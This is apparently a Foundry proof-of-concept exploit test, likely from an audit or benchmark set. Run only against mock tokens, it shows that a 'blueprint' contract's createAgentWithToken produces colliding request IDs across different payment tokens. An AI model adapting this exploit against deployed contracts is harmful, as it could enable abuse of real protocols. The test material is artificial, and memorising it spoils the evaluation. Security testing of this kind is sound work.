// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_185_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);

        MockERC20 token2 = new MockERC20();
        mockToken.mint(attacker, 1000 ether);
        token2.mint(attacker, 1000 ether);

        _measureToken(address(token2));
        _attacker(attacker);
        _protocol(address(blueprint));

        _configurePayments(address(mockToken), address(token2));

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        token2.approve(address(blueprint), type(uint256).max);

        bytes32 req1 = blueprint.createAgentWithToken(pid, proposal, address(0), url, address(mockToken));

        bool ok2;
        bytes32 req2;
        try blueprint.createAgentWithToken(pid, proposal, address(0), url, address(token2)) returns (bytes32 r) {
            ok2 = true;
            req2 = r;
        } catch {}
        vm.stopPrank();

        assertTrue(ok2, "second createAgentWithToken reverted; no request collision");
        assertEq(req1, req2, "requestID did not collide across tokenAddress values");
    }

    function _configurePayments(address t1, address t2) private {
        blueprint.addPaymentAddress(t1);
        blueprint.addPaymentAddress(t2);
        blueprint.setCreateAgentTokenCost(t1, 100 ether);
        blueprint.setCreateAgentTokenCost(t2, 100 ether);
    }
}
